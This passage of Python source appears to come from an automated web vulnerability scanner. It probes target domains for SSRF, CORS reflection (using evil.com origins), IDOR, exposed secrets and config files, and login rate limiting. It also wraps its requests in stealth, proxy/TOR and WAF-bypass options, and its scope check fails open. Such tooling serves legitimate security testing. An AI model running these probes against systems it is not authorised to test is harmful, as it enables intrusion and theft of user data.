                            f"Internal service response detected: '{indicator}' found in response",
                            payload,
                            "Validate and whitelist allowed URLs. Block internal IP ranges. Use a URL parser to check the resolved IP before fetching.",
                        )
                        return True

            except BaseException:
                pass
            return False

    for target in ssrf_targets[:10]:
        for payload in SSRF_PAYLOADS[:5]:
            found = await test_ssrf(target, payload)
            if found:
                break


async def probe_cors(knowledge: TargetKnowledge, client: httpx.AsyncClient) -> None:
    """Test for exploitable CORS misconfigurations."""
    if not knowledge.endpoints and not knowledge.api_endpoints:
        return  # Nothing to test
    sem = asyncio.Semaphore(MAX_CONCURRENT)
    domain = knowledge.domain

    test_origins = [
        f"https://evil.com",
        f"https://{domain}.evil.com",
        f"https://evil{domain}",
        "null",
        f"https://{domain}",  # legit -- should work
    ]

    endpoints_to_test = knowledge.endpoints[:10] + knowledge.api_endpoints[:10]

    async def test_cors(url: str, origin: str):
        async with sem:
            try:
                resp = await client.get(
                    url,
                    headers={"Origin": origin, "User-Agent": _rand_ua()},
                    timeout=REQUEST_TIMEOUT,
                    follow_redirects=True,
                )
                knowledge.attempts += 1

                acao = resp.headers.get("access-control-allow-origin", "")
                acac = resp.headers.get("access-control-allow-credentials", "")

                if acao == "*" and acac.lower() == "true":
                    knowledge.add_finding(
                        "CORS Misconfiguration",
                        "high",
                        url,
                        "ACAO: * with Allow-Credentials: true. Any site can steal authenticated data.",
                        f"Origin: {origin}",
                        "Don't use wildcard ACAO with credentials. Whitelist specific origins.",
                    )
                    return True

                if "evil.com" in origin and "evil.com" in acao:
                    sev = "high" if acac.lower() == "true" else "medium"
                    knowledge.add_finding(
                        "CORS Misconfiguration",
                        sev,
                        url,
                        f"Reflects attacker origin. ACAO: {acao}, Credentials: {acac}",
                        f"Origin: {origin}",
                        "Validate the Origin header against a strict whitelist. Don't reflect arbitrary origins.",
                    )
                    return True

                if origin == "null" and acao == "null":
                    knowledge.add_finding(
                        "CORS Misconfiguration",
                        "medium",
                        url,
                        "Accepts 'null' origin. Sandboxed pages (iframes) can make cross-origin requests.",
                        "Origin: null",
                        "Never whitelist the 'null' origin.",
                    )
                    return True

            except BaseException:
                pass
            return False

    for endpoint in endpoints_to_test:
        for origin in test_origins:
            try:
                found = await asyncio.wait_for(test_cors(endpoint, origin), timeout=10)
                if found:
                    break
            except BaseException:
                pass


# ─────────────────────────────────────────
# PHASE 3: DEEP SCAN -- JS analysis, info disclosure
# ─────────────────────────────────────────

async def scan_js_files(knowledge: TargetKnowledge, client: httpx.AsyncClient) -> None:
    """Analyze JavaScript files for secrets, API keys, and hidden endpoints."""
    sem = asyncio.Semaphore(MAX_CONCURRENT)

    async def analyze_js(url: str):
        async with sem:
            try:
                resp = await client.get(url, timeout=REQUEST_TIMEOUT)
                knowledge.attempts += 1
                content = resp.content.decode('utf-8', errors='replace')

                if len(content) < 10:
                    return

                # Search for sensitive patterns
                for name, pattern in SENSITIVE_PATTERNS.items():
                    matches = re.findall(pattern, content)
                    if matches:
                        # Filter out obvious false positives
                        for match in matches[:3]:
                            match_str = match if isinstance(match, str) else str(match)
                            if len(match_str) > 5 and match_str not in ("example", "placeholder", "YOUR_API_KEY"):
                                knowledge.add_finding(
                                    "Sensitive Data Exposure",
                                    "high" if "key" in name.lower() or "token" in name.lower() or "private" in name.lower() else "medium",
                                    url,
                                    f"{name} found: {match_str[:60]}{'...' if len(match_str) > 60 else ''}",
                                    "",
                                    f"Remove {name} from client-side code. Use environment variables and server-side proxy.",
                                )

                # Find hidden API endpoints
                api_matches = re.findall(r'["\']/(api/[v]?\d*/?\w+)["\']', content, re.I)
                for api in api_matches:
                    full = f"https://{knowledge.domain}/{api}"
                    if full not in knowledge.api_endpoints:
                        knowledge.api_endpoints.append(full)
                        knowledge.add_insight(f"Hidden API endpoint found in JS: {api}")

            except BaseException:
                pass

    await asyncio.gather(*[analyze_js(url) for url in knowledge.js_files[:20]])


async def scan_info_disclosure(knowledge: TargetKnowledge, client: httpx.AsyncClient) -> None:
    """Check for information disclosure through common exposed paths."""
    sem = asyncio.Semaphore(MAX_CONCURRENT)
    base_url = knowledge.base_url or f"https://{knowledge.domain}"

    async def check_path(path: str):
        async with sem:
            url = f"{base_url}{path}"
            try:
                resp = await client.get(url, timeout=REQUEST_TIMEOUT, follow_redirects=True)
                knowledge.attempts += 1

                if resp.status_code != 200:
                    return

                body = resp.content.decode('utf-8', errors='replace')
                size = len(body)

                # Skip tiny responses (likely custom 404s)
                if size < 50:
                    return

                # Specific checks
                if path == "/.env" and ("DB_" in body or "API_KEY" in body or "SECRET" in body):
                    knowledge.add_finding(
                        "Exposed Environment File",
                        "critical",
                        url,
                        f".env file exposed with {size} bytes. May contain database credentials, API keys.",
                        "",
                        "Block access to .env in web server config. Add to .gitignore.",
                    )
                elif path.startswith("/.git"):
                    knowledge.add_finding(
                        "Exposed Git Repository",
                        "high",
                        url,
                        "Git repository metadata exposed. Attacker can reconstruct source code.",
                        "",
                        "Block access to .git/ directory in web server config.",
                    )
                elif path == "/phpinfo.php" or path == "/info.php":
                    if "phpinfo()" in body or "PHP Version" in body:
                        knowledge.add_finding(
                            "PHP Info Exposed",
                            "medium",
                            url,
                            "phpinfo() page accessible. Reveals server config, PHP version, modules.",
                            "",
                            "Remove phpinfo files from production.",
                        )
                elif "swagger" in path or "graphql" in path or "graphiql" in path:
                    if size > 200:
                        knowledge.add_finding(
                            "API Documentation Exposed",
                            "low",
                            url,
                            f"API docs/playground accessible ({size} bytes). May reveal internal endpoints.",
                            "",
                            "Restrict API documentation to authenticated users only.",
                        )
                elif path in ("/debug", "/debug/vars", "/debug/pprof", "/_debug", "/__debug__"):
                    if size > 100:
                        knowledge.add_finding(
                            "Debug Endpoint Exposed",
                            "high",
                            url,
                            "Debug endpoint accessible. May reveal internal state, memory, goroutines.",
                            "",
                            "Disable debug endpoints in production.",
                        )
                elif path.startswith("/actuator"):
                    if size > 100:
                        knowledge.add_finding(
                            "Spring Actuator Exposed",
                            "high",
                            url,
                            "Spring Boot Actuator endpoint exposed. May reveal env vars, health info.",
                            "",
                            "Restrict actuator endpoints. Use management.endpoints.web.exposure.exclude.",
                        )
                elif path == "/wp-json/wp/v2/users":
                    if '"id"' in body and '"name"' in body:
                        knowledge.add_finding(
                            "WordPress User Enumeration",
                            "medium",
                            url,
                            "WordPress REST API exposes user list with IDs and names.",
                            "",
                            "Disable REST API user endpoint or require authentication.",
                        )
                elif path.endswith(".sql") or path.endswith(".bak"):
                    if size > 500:
                        knowledge.add_finding(
                            "Database Backup Exposed",
                            "critical",
                            url,
                            f"Database backup file accessible ({size} bytes).",
                            "",
                            "Remove backup files from web root. Never store backups in public directories.",
                        )

                # Check for stack traces / debug info in any response
                error_indicators = [
                    "Traceback (most recent call last)",
                    "Exception in thread",
                    "at java.",
                    "at org.",
                    "stack trace:",
                    "Debug mode is on",
                    "DJANGO_SETTINGS_MODULE",
                ]
                for indicator in error_indicators:
                    if indicator in body:
                        knowledge.add_finding(
                            "Debug/Error Information Disclosure",
                            "medium",
                            url,
                            f"Debug info found: '{indicator}'",
                            "",
                            "Disable debug mode in production. Use custom error pages.",
                        )
                        break

            except BaseException:
                pass

    await asyncio.gather(*[check_path(p) for p in INFO_DISCLOSURE_PATHS])


async def probe_rate_limiting(knowledge: TargetKnowledge, client: httpx.AsyncClient) -> None:
    """Test if login/auth endpoints have rate limiting."""
    auth_endpoints = [e for e in knowledge.endpoints if any(p in e.lower() for p in ["/login", "/signin", "/auth", "/api/login", "/api/auth"])]

    if not auth_endpoints:
        # Try common ones
        base = knowledge.base_url or f"https://{knowledge.domain}"
        auth_endpoints = [f"{base}/login", f"{base}/api/login", f"{base}/signin"]

    for endpoint in auth_endpoints[:3]:
        blocked = False
        for i in range(12):
            try:
                resp = await client.post(
                    endpoint,
                    data={"username": "test@test.com", "password": f"wrong{i}"},
                    timeout=REQUEST_TIMEOUT,
                    follow_redirects=True,
                )
                knowledge.attempts += 1

                if resp.status_code == 429 or "rate limit" in resp.content.decode('utf-8', errors='replace').lower() or "too many" in resp.content.decode('utf-8', errors='replace').lower():
                    blocked = True
                    break
            except Exception:
                break

        if not blocked:
            knowledge.add_finding(
                "Missing Rate Limiting",
                "medium",
                endpoint,
                f"No rate limiting after 12 rapid login attempts. Brute force possible.",
                "12 POST requests with wrong credentials",
                "Implement rate limiting (e.g., 5 attempts per minute). Add CAPTCHA after failed attempts. Use account lockout.",
            )


# ─────────────────────────────────────────
# PHASE 4: CHAIN -- combine findings for deeper attacks
# ─────────────────────────────────────────

async def chain_findings(knowledge: TargetKnowledge, client: httpx.AsyncClient) -> None:
    """Use what we learned to find deeper bugs. This is the 'self-studying' part."""

    # Chain 1: Reflected param + no CSP = XSS is exploitable
    has_xss = any(f["type"] == "Reflected XSS" for f in knowledge.findings)
    has_csp = "content-security-policy" in {k.lower() for k in knowledge.interesting_headers}

    if has_xss and not has_csp:
        knowledge.add_insight("CHAIN: XSS found + no CSP header = XSS is fully exploitable, can steal cookies")
        for f in knowledge.findings:
            if f["type"] == "Reflected XSS":
                f["severity"] = "critical"
                f["evidence"] += " | CHAINED: No CSP header, XSS can execute arbitrary JS including cookie theft."

    # Chain 2: CORS + authentication = steal user data
    has_cors = any(f["type"] == "CORS Misconfiguration" for f in knowledge.findings)
    has_auth = any("/login" in e or "/auth" in e for e in knowledge.endpoints)

    if has_cors and has_auth:
        knowledge.add_insight("CHAIN: CORS misconfig + auth endpoints = attacker can steal authenticated user data cross-origin")
        for f in knowledge.findings:
            if f["type"] == "CORS Misconfiguration":
                f["evidence"] += " | CHAINED: Auth endpoints present. Attacker page can make authenticated requests and read responses."

    # Chain 3: Open redirect + SSRF params = bypass SSRF filters
    has_redirect = any(f["type"] == "Open Redirect" for f in knowledge.findings)
    if has_redirect and any(p["param"].lower() in SSRF_PARAMS for p in knowledge.parameters):
        knowledge.add_insight("CHAIN: Open redirect can be used to bypass SSRF URL validation")

    # Chain 4: If we found hidden API endpoints in JS, test them for auth bypass
    for api_url in knowledge.api_endpoints[:10]:
        try:
            # Try accessing without auth
            resp = await client.get(api_url, timeout=REQUEST_TIMEOUT)
            knowledge.attempts += 1

            if resp.status_code == 200:
                try:
                    data = resp.json()
                    if isinstance(data, (list, dict)) and len(str(data)) > 100:
                        knowledge.add_finding(
                            "Broken Access Control",
                            "high",
                            api_url,
                            f"API endpoint accessible without authentication. Returns {type(data).__name__} with data.",
                            "No auth token sent",
                            "Require authentication for all API endpoints. Implement proper access control.",
                        )
                except (json.JSONDecodeError, ValueError):
                    pass
        except Exception:
            pass

    # Chain 5: IDOR -- if we found numeric ID params, try incrementing
    for param_info in knowledge.parameters:
        value = param_info.get("sample_value", "")
        if value.isdigit() and int(value) > 0:
            try:
                # Try accessing adjacent IDs
                original_url = f"{param_info['url']}?{param_info['param']}={value}"
                tampered_url = f"{param_info['url']}?{param_info['param']}={int(value) + 1}"

                resp_orig = await client.get(original_url, timeout=REQUEST_TIMEOUT, follow_redirects=True)
                resp_tampered = await client.get(tampered_url, timeout=REQUEST_TIMEOUT, follow_redirects=True)
                knowledge.attempts += 2

                # If both return 200 with different content, possible IDOR
                if (resp_orig.status_code == 200 and resp_tampered.status_code == 200
                        and resp_orig.text != resp_tampered.text
                        and len(resp_tampered.text) > 100):
                    knowledge.add_finding(
                        "Potential IDOR",
                        "high",
                        f"{param_info['url']}?{param_info['param']}=",
                        f"Incrementing ID from {value} to {int(value)+1} returns different data. May expose other users' resources.",
                        f"Original: {value}, Tampered: {int(value)+1}",
                        "Use UUIDs instead of sequential IDs. Implement proper authorization checks.",
                    )

            except BaseException:
                pass


# ─────────────────────────────────────────
# HELPERS
# ─────────────────────────────────────────

def _guess_db(error: str) -> str:
    error_lower = error.lower()
    if "mysql" in error_lower:
        return "MySQL"
    elif "postgresql" in error_lower or "pg_" in error_lower:
        return "PostgreSQL"
    elif "ora-" in error_lower:
        return "Oracle"
    elif "microsoft" in error_lower or "mssql" in error_lower:
        return "MSSQL"
    elif "sqlite" in error_lower:
        return "SQLite"
    return "Unknown"


# ─────────────────────────────────────────
# MAIN ENTRY POINT
# ─────────────────────────────────────────

async def intelligent_hunt(
    domain: str, 
    aggressive: bool = False, 
    progress_callback=None, 
    callback_url: str = None, 
    profile: str = "default", 
    mode: str = "balanced",
    phase_mask: Optional[Dict[str, bool]] = None,
    resume_state: Optional[Dict] = None,
) -> dict:
    """
    Run the full intelligent bug hunting pipeline.

    Phases:
    1.  DISCOVER -- crawl and map the attack surface
    1b. WAYBACK -- pull forgotten endpoints from the Wayback Machine
    2.  SMART RECON -- tech-aware wordlists + JS framework analysis
    3.  PROBE -- XSS, SQLi, CSRF, LFI, SSRF, CORS, open redirect
    3b. CONTEXT XSS -- detect reflection context, sniper payloads
    3c. TIME SQLi -- time-based blind injection for hidden databases
    3d. IDOR HUNT -- test every ID parameter for object reference flaws
    4.  DEEP SCAN -- info disclosure, rate limiting
    5.  ADVANCED ATTACKS -- session, logic, race, smuggling, cache
    6.  BLIND PAYLOADS -- inject callback payloads (if callback_url provided)
    7.  CHAIN v2 -- 11-rule chain engine to combine findings
    8.  EXPLOIT GEN -- auto-generate exploits for all confirmed findings

    Returns knowledge graph with all findings + exploits.
    """
    knowledge = TargetKnowledge(domain=domain)

    # ═══════════════════════════════════════════════
    # RESUME LOGIC: Restore from saved state if provided
    # ═══════════════════════════════════════════════
    if resume_state:
        saved = resume_state
        # Restore knowledge
        knowledge.endpoints = saved.get("endpoints", [])
        knowledge.parameters = saved.get("parameters", [])
        knowledge.forms = saved.get("forms", [])
        knowledge.reflected_params = saved.get("reflected_params", [])
        knowledge.api_endpoints = saved.get("api_endpoints", [])
        knowledge.waf_detected = saved.get("waf", "")
        for f in saved.get("findings", []):
            knowledge.findings.append(f)
        
        # Skip phases already completed
        completed_phase = saved.get("phase", "")
        phase_order = [
            "discover", "smart_wordlist", "js_recon", "xss", "sqli", "redirect",
            "ssrf", "cors", "csrf", "lfi", "context_xss", "time_sqli", "idor",
            "diff", "api_probe", "deep", "advanced", "jwt", "nosql", "graphql",
            "upload", "dom_xss", "xxe", "ssrf_attack", "pp", "race", "ssti",
            "payment", "deser", "extras", "oauth", "cloud_infra", "blind", "chain", "nuclei",
        ]
        if completed_phase in phase_order:
            skip_index = phase_order.index(completed_phase)
            if phase_mask is None:
                phase_mask = {}
            for name in phase_order[:skip_index + 1]:
                phase_mask[name] = False
        cb("resume", f"Resumed from phase '{completed_phase}', {len(knowledge.findings)} findings restored.")

    # Fix Windows encoding issues globally
    import sys as _sys
    if hasattr(_sys.stdout, 'reconfigure'):
        try:
            _sys.stdout.reconfigure(encoding='utf-8', errors='replace')
        except Exception:
            pass

    # Shorthand callback -- safe to call even if progress_callback is None
    def cb(label, msg):
        if progress_callback:
            try:
                progress_callback(label, str(msg).encode('utf-8', errors='replace').decode('utf-8'))
            except BaseException:
                pass

    # ═══════════════════════════════════════════════
    # SCOPE CHECK: Make sure we're authorized to scan
    # ═══════════════════════════════════════════════
    try:
        from modules.scope_checker import check_scope
        scope = check_scope(domain)
        if not scope["allowed"]:
            return {
                "domain": domain,
                "error": f"SCOPE BLOCKED: {scope['reason']}",
                "findings": [],
                "total_findings": 0,
            }
        if scope.get("warning"):
            if progress_callback:
                progress_callback("scope_warning", scope["warning"])
    except Exception:
        pass  # Don't block scan if scope checker fails

    # ═══════════════════════════════════════════════
    # INIT: Stealth system + Request logger + Scan config
    # ═══════════════════════════════════════════════
    from modules.stealth import StealthClient, get_stealth_client
    from modules.request_logger import RequestLogger

    # Load scan config
    scan_config = {}
    try:
        config_path = Path(__file__).parent.parent / "scan_config.json"
        if config_path.exists():
            scan_config = json.loads(config_path.read_text(encoding="utf-8"))
    except Exception:
        pass

    # Apply profile overrides
    if profile != "default" and profile in scan_config.get("profiles", {}):
        profile_overrides = scan_config["profiles"][profile]
        for key, value in profile_overrides.items():
            parts = key.split(".")
            obj = scan_config
            for p in parts[:-1]:
                obj = obj.setdefault(p, {})
            obj[parts[-1]] = value
        scan_config["profile"] = profile

    # Configure stealth based on scan_config
    stealth_cfg = scan_config.get("stealth", {})
    if profile == "stealth":
        stealth = get_stealth_client("high")
    elif profile == "paranoid":
        stealth = get_stealth_client("paranoid")
    elif profile == "aggressive":
        stealth = get_stealth_client("low")
    else:
        stealth = get_stealth_client("medium")

    # Log stealth status
    stealth_status = stealth.status()
    cb("stealth_init", f"Stealth: level={stealth_status['level']} | proxy={stealth_status['proxy']} | TOR={'YES' if stealth_status['tor_detected'] else 'NO'}")

    # Configure request logger
    log_file = scan_config.get("output", {}).get("log_file", f"output/request_log_{domain.replace('.','_')}.jsonl")
    req_logger = RequestLogger(log_file=log_file)

    # Apply speed settings from config
    speed_cfg = scan_config.get("speed", {})
    effective_timeout = speed_cfg.get("timeout_seconds", REQUEST_TIMEOUT)
    effective_concurrent = speed_cfg.get("max_concurrent", MAX_CONCURRENT)

    # Build client with proxy if available
    _client_kwargs = dict(verify=False, headers=stealth.get_random_headers(), follow_redirects=True, timeout=effective_timeout)
    _proxies = stealth.proxy_mgr.build_httpx_proxies()
    if _proxies:
        _client_kwargs["proxies"] = _proxies

    # Create client WITHOUT async context manager to allow nested clients in modules
    _raw_client = httpx.AsyncClient(**_client_kwargs)

    try:
        # Wrap client to log every request
        class LoggingClient:
            """Wrapper that logs every HTTP request/response."""
            def __init__(self, client, logger):
                self._client = client
                self._logger = logger

            def _safe_log(self, method, url, status, elapsed):
                try:
                    self._logger.log(method, str(url).encode('utf-8', errors='replace').decode('utf-8'), status, duration_ms=elapsed)
                except Exception:
                    pass

            async def get(self, url, **kwargs):
                import time as _time
                start = _time.monotonic()
                try:
                    resp = await self._client.get(url, **kwargs)
                    elapsed = (_time.monotonic() - start) * 1000
                    self._safe_log("GET", url, resp.status_code, elapsed)
                    return resp
                except BaseException:
                    raise

            async def post(self, url, **kwargs):
                import time as _time
                start = _time.monotonic()
                try:
                    resp = await self._client.post(url, **kwargs)
                    elapsed = (_time.monotonic() - start) * 1000
                    self._safe_log("POST", url, resp.status_code, elapsed)
                    return resp
                except BaseException:
                    raise

            async def head(self, url, **kwargs):
                import time as _time
                start = _time.monotonic()
                try:
                    resp = await self._client.head(url, **kwargs)
                    elapsed = (_time.monotonic() - start) * 1000
                    self._safe_log("HEAD", url, resp.status_code, elapsed)
                    return resp
                except BaseException:
                    raise

            def __getattr__(self, name):
                return getattr(self._client, name)

        client = LoggingClient(_raw_client, req_logger)

        # ═══════════════════════════════════════════════
        # Phase 1: DISCOVERY
        # ═══════════════════════════════════════════════
        # ═══════════════════════════════════════════════
        # Phase 0: WAF FINGERPRINTING (know your enemy first)
        # ═══════════════════════════════════════════════
        waf_data = {}
        try:
            from modules.waf_fingerprint import hunt_waf
            cb("waf", "Fingerprinting WAF...")
            waf_data = await hunt_waf(domain)
            waf_name = waf_data.get("detected", "None")
            if waf_name:
                knowledge.waf_detected = waf_name
                knowledge.add_insight(f"WAF: {waf_name} (confidence: {waf_data.get('confidence', 0)}%)")
                # Store bypass payloads for probe functions to use
                bypass = waf_data.get("bypass_payloads", {})
                if bypass.get("xss"):
                    knowledge.waf_xss_bypasses = bypass["xss"]
                if bypass.get("sqli"):
                    knowledge.waf_sqli_bypasses = bypass["sqli"]
            for f in waf_data.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            cb("waf_done", f"WAF: {waf_name or 'None detected'}")
        except BaseException as e:
            cb("waf_done", f"WAF fingerprint: {e}")

        # ═══════════════════════════════════════════════
        # Phase 1: DISCOVERY -- Subdomains, endpoints, params
        # ═══════════════════════════════════════════════
        if not phase_mask or phase_mask.get("discover", True):
            cb("discover", "Mapping attack surface...")
            await discover_endpoints(domain, knowledge, client)
            # Sanitize and cap -- remove non-ASCII URLs, cap to prevent RAM overload
            def _safe_url(u):
                try:
                    return u.encode('ascii', errors='ignore').decode('ascii')
                except Exception:
                    return ""
            knowledge.endpoints   = [u for u in knowledge.endpoints[:100] if _safe_url(u)]
            knowledge.parameters  = knowledge.parameters[:100]
            knowledge.js_files    = [u for u in knowledge.js_files[:50] if _safe_url(u)]

            # Brief pause to let connections settle after crawling
            await asyncio.sleep(0.5)
            cb("discover_done", f"{len(knowledge.endpoints)} endpoints, {len(knowledge.parameters)} params, {len(knowledge.js_files)} JS")
            
            # Save state after phase completion
            try:
                from modules.scan_state import save_state
                save_state(domain, knowledge, "discover")
            except Exception:
                pass
        else:
            cb("discover_skip", "Phase 'discover' skipped via phase_mask")

        # ═══════════════════════════════════════════════
        # Phase 1a: DNS RECON (zone transfer, vhost, ASN, OS, reverse DNS)
        # ═══════════════════════════════════════════════
        try:
            from modules.dns_recon import full_dns_recon
            cb("dns_recon", "DNS recon (zone transfer, virtual hosts, ASN, OS fingerprint)...")
            dns_results = await full_dns_recon(domain)
            for f in dns_results.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))
            knowledge.attempts += dns_results.get("tested", 0)
            os_guess = dns_results.get("os_guess", "Unknown")
            vhosts = len(dns_results.get("virtual_hosts", []))
            cb("dns_recon_done", f"OS: {os_guess}, {vhosts} vhosts, ASN: {dns_results.get('asn', 'N/A')}")
        except BaseException as e:
            cb("dns_recon_done", f"DNS recon: {e}")

        # ═══════════════════════════════════════════════
        # Phase 1b: CERT TRANSPARENCY + GITHUB RECON
        # ═══════════════════════════════════════════════
        # Phase 1b: CERT TRANSPARENCY (sync urllib, no nested event loop)
        try:
            cb("ct", "Certificate transparency log scanning...")
            import urllib.request as _ur, json as _json
            def _fetch_ct_sync():
                url = f"https://crt.sh/?q=%.{domain}&output=json"
                req = _ur.Request(url, headers={"User-Agent": "Mozilla/5.0"})
                try:
                    with _ur.urlopen(req, timeout=20) as r:
                        data = _json.loads(r.read().decode("utf-8", errors="replace"))
                    subs = list({e["name_value"].lower().replace("*.", "")
                                 for e in data if domain in e.get("name_value", "")
                                 and e.get("name_value", "").endswith(domain)})
                    return subs
                except Exception:
                    return []
            ct_subs = await asyncio.get_running_loop().run_in_executor(None, _fetch_ct_sync)
            for sub in ct_subs[:50]:
                safe_sub = sub.encode("ascii", errors="ignore").decode("ascii")
                if safe_sub and safe_sub not in knowledge.endpoints:
                    knowledge.endpoints.append(f"https://{safe_sub}")
            cb("ct_done", f"{len(ct_subs)} subdomains from CT, 0 findings")
        except BaseException as e:
            cb("ct_done", f"CT skipped: {type(e).__name__}")

        try:
            # GitHub recon requires a GitHub API token -- skipped in automated scans
            cb("github_done", "GitHub recon skipped (requires GITHUB_TOKEN env var)")
        except BaseException as e:
            cb("github_done", f"GitHub: {e}")

        # ═══════════════════════════════════════════════
        # Phase 1c: WAYBACK MACHINE RECON
        # ═══════════════════════════════════════════════
        wayback_data = {}
        try:
            cb("wayback", "Searching Wayback Machine for forgotten endpoints...")
            try:
                from modules.wayback_recon import fetch_wayback_urls, categorize_urls
                # Run in new ProactorEventLoop to isolate from main connection pool
                def _run_wayback():
                    import asyncio as _a, sys as _s
                    if _s.platform == "win32":
                        loop = _a.ProactorEventLoop()
                    else:
                        loop = _a.new_event_loop()
                    try:
                        return loop.run_until_complete(fetch_wayback_urls(domain, limit=150))
                    except Exception:
                        return []
                    finally:
                        try:
                            loop.close()
                        except Exception:
                            pass
                raw_urls = await asyncio.wait_for(
                    asyncio.get_running_loop().run_in_executor(None, _run_wayback),
                    timeout=35
                )
                # Sanitize URLs -- remove any with non-ASCII chars (Cyrillic etc.) to avoid encoding crashes
                wb_urls = [u for u in raw_urls if all(ord(c) < 128 for c in u)]
                wb_cats = categorize_urls(wb_urls, domain)
                # Build findings from categories without live probing
                wb_findings = []
                for f_url in wb_cats.get("backup_files", [])[:5]:
                    wb_findings.append({"type": "Backup File (Wayback)", "severity": "high", "location": f_url, "evidence": "Backup file found in Wayback Machine history", "payload": "", "remediation": "Remove backup files from web root"})
                for f_url in wb_cats.get("config_files", [])[:5]:
                    wb_findings.append({"type": "Config File (Wayback)", "severity": "high", "location": f_url, "evidence": "Config file found in Wayback Machine history", "payload": "", "remediation": "Remove config files from web root"})
                for f_url in wb_cats.get("debug_endpoints", [])[:3]:
                    wb_findings.append({"type": "Debug Endpoint (Wayback)", "severity": "medium", "location": f_url, "evidence": "Debug endpoint found in Wayback Machine history", "payload": "", "remediation": "Disable debug endpoints in production"})
                wayback_data = {
                    "total_wayback_urls": len(wb_urls),
                    "probe_results": {"alive": 0},
                    "findings": wb_findings,
                    "api_endpoints": wb_cats.get("api_endpoints", [])[:20],
                    "admin_panels": wb_cats.get("admin_panels", [])[:10],
                    "auth_endpoints": wb_cats.get("auth_endpoints", [])[:10],
                }
            except BaseException as _be:
                wayback_data = {}
                cb("wayback_done", f"Wayback skipped: {type(_be).__name__}")

            wb_total = wayback_data.get("total_wayback_urls", 0)
            wb_alive = wayback_data.get("probe_results", {}).get("alive", 0)

            # Add wayback findings
            for f in wayback_data.get("findings", []):
                knowledge.add_finding(f["type"], f["severity"], f["location"], f["evidence"], f.get("payload", ""), f.get("remediation", ""))

            # Add discovered API endpoints to our knowledge
            for api_url in wayback_data.get("api_endpoints", []):
                if api_url not in knowledge.api_endpoints:
                    knowledge.api_endpoints.append(api_url)

            # Add discovered endpoints to scan pool
            for ep in wayback_data.get("admin_panels", []) + wayback_data.get("auth_endpoints", []):
                if ep not in knowledge.endpoints:
                    knowledge.endpoints.append(ep)

            if wb_total > 0:
                knowledge.add_insight(f"Wayback Machine: {wb_total} historical URLs, {wb_alive} still alive")

            cb("wayback_done", f"{wb_total} URLs from Wayback, {wb_alive} still alive, {len(wayback_data.get('findings', []))} findings")
        except BaseException as e:
            cb("wayback_done", f"Wayback: {e}")

        # ═══════════════════════════════════════════════
        # Phase 2: SMART RECON (tech-aware)
        # ═══════════════════════════════════════════════

        # 2a: Smart wordlist -- pick payloads based on detected tech
        tech_findings_count = 0
        try:
            from modules.smart_wordlist import get_payloads_for_tech
            tech_payloads = get_payloads_for_tech(knowledge.technologies)
            matched_techs = tech_payloads.get("matched_techs", [])
            if matched_techs:
                cb("smart_wordlist", f"Tech detected: {', '.join(matched_techs)}. Loading targeted payloads...")

                # Test tech-specific paths
                for path_info in tech_payloads.get("paths", [])[:40]:
                    path = path_info["path"]
                    source = path_info["source"]
                    try:
                        test_url = f"{knowledge.base_url}{path}"
                        resp = await client.get(test_url, timeout=REQUEST_TIMEOUT)
                        knowledge.attempts += 1
                        if resp.status_code == 200 and len(resp.content.decode('utf-8', errors='replace')) > 50:
                            knowledge.endpoints.append(test_url)
                    except Exception:
                        pass

                # Test tech-specific vulns
                for vuln in tech_payloads.get("vulns", [])[:15]:
                    try:
                        vuln_path = vuln.get("path", "")
                        test_url = f"{knowledge.base_url}{vuln_path}"
                        if vuln.get("method", "GET") == "POST":
                            resp = await client.post(test_url, content=vuln.get("body", ""), timeout=REQUEST_TIMEOUT)
                        else:
                            resp = await client.get(test_url, timeout=REQUEST_TIMEOUT)
                        knowledge.attempts += 1

                        body = resp.content.decode('utf-8', errors='replace')
                        match_str = vuln.get("match", "")
                        status_match = vuln.get("status_match")

                        found = False
                        if match_str and match_str.lower() in body.lower():
                            found = True
                        if status_match and resp.status_code == status_match and len(body) > 100:
                            found = True

                        if found:
                            severity = vuln.get("severity", "medium")
                            knowledge.add_finding(
                                vuln["name"], severity, test_url,
                                f"Tech-specific vulnerability ({source}). {vuln.get('note', '')}",
                                vuln_path,
                                f"Fix the {vuln['name']} vulnerability. See {source} security docs.",
                            )
                            tech_findings_count += 1

                    except Exception:
                        pass

                # Add tech-specific params to test pool
                for param_info in tech_payloads.get("params", [])[:10]:
                    url = f"{knowledge.base_url}{param_info.get('url', '/')}"
                    param = param_info.get("param", "")
                    for value in param_info.get("values", [])[:2]:
                        try:
                            test_url = f"{url}?{param}={urllib.parse.quote(value)}"
                            resp = await client.get(test_url, timeout=REQUEST_TIMEOUT)
                            knowledge.attempts += 1
                            if resp.status_code == 200 and value in resp.content.decode('utf-8', errors='replace'):
                                knowledge.add_finding(
                                    f"Tech-Specific Vulnerability ({param})",
                                    "medium", test_url,
                                    f"Parameter '{param}' accepts value '{value}' and reflects in response",
                                    f"{param}={value}",
                                    f"Validate and sanitize the '{param}' parameter.",
                                )
                                tech_findings_count += 1
                        except Exception:
                            pass

                cb("smart_wordlist_done", f"{tech_findings_count} tech-specific findings from {len(matched_techs)} technologies")
            else:
                cb("smart_wordlist_done", "No tech-specific payloads matched")
        except BaseException as e:
            cb("smart_wordlist_done", f"Smart wordlist: {e}")

        # 2b: JS Framework Recon
        js_recon_data = {}
        try:
            from modules.js_recon import full_js_recon
            cb("js_recon", "Deep JS framework analysis (routes, source maps, secrets)...")
            js_recon_data = await full_js_recon(domain)

            frameworks = js_recon_data.get("frameworks", [])
            if frameworks:
                knowledge.add_insight(f"JS frameworks: {', '.join(frameworks)}")

            # Source maps = exposed source code
            for sm in js_recon_data.get("source_maps", []):
                knowledge.add_finding(
                    "Exposed Source Maps", "medium", sm["url"],
                    f"{sm['framework']} source map exposed ({sm['size']} bytes). Contains original source code, API keys, and business logic.",
                    sm["url"],
                    "Remove .map files from production. Set 'devtool: false' in webpack config.",
                )

            # Hidden admin routes from JS
            for route in js_recon_data.get("admin_routes", []):
                full_url = f"{knowledge.base_url}{route['route']}"
                if full_url not in knowledge.endpoints:
                    knowledge.endpoints.append(full_url)
                    knowledge.add_insight(f"Hidden admin route in JS: {route['route']}")

            # API routes
            for route in js_recon_data.get("api_routes", []):
                full_url = f"{knowledge.base_url}{route['route']}"
                if full_url not in knowledge.api_endpoints:
                    knowledge.api_endpoints.append(full_url)

            # Hardcoded secrets
            for val in js_recon_data.get("hardcoded_values", []):
